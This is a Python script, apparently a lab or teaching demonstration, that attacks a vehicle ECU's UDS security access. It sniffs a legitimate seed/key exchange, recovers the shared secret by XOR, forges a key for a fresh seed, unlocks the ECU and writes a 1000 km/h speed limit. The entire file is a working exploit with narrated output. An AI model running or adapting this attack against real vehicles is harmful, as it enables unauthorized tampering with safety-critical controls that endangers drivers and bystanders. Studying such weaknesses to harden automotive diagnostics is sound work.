import struct
from attacks.sniffer import Sniffer
from uds.tester import UDSTester, show


def recover_secret(seed, key):
    """XOR is reversible: secret = seed XOR key."""
    return seed ^ key


def forge_key(seed, secret):
    return (seed ^ secret) & 0xFFFF


def run_attack():
    sniffer = Sniffer()
    print("Attacker is sniffing the bus, waiting for a legitimate unlock...\n")
    captured = sniffer.capture_seed_key(timeout=10)
    sniffer.shutdown()

    if captured is None:
        print("No seed/key pair observed in time.")
        return

    seed, key = captured
    secret = recover_secret(seed, key)
    print(f"\nRecovered secret = seed XOR key = {secret:#06x}\n")

    print("Attacker now unlocks the ECU on their OWN, using only the recovered secret:")
    tester = UDSTester()
    tester.request([0x10, 0x03])              # extended session
    r = tester.request([0x27, 0x01])           # ask for a fresh seed
    show(r)
    new_seed = struct.unpack(">H", r[2:4])[0]
    forged_key = forge_key(new_seed, secret)
    show(tester.request([0x27, 0x02] + list(struct.pack(">H", forged_key))))

    print("\nAttacker writes a dangerously high speed limit:")
    show(tester.request([0x2E, 0x01, 0x00, 0x03, 0xE8]))  # 1000 km/h
    show(tester.request([0x22, 0x01, 0x00]))

    tester.shutdown()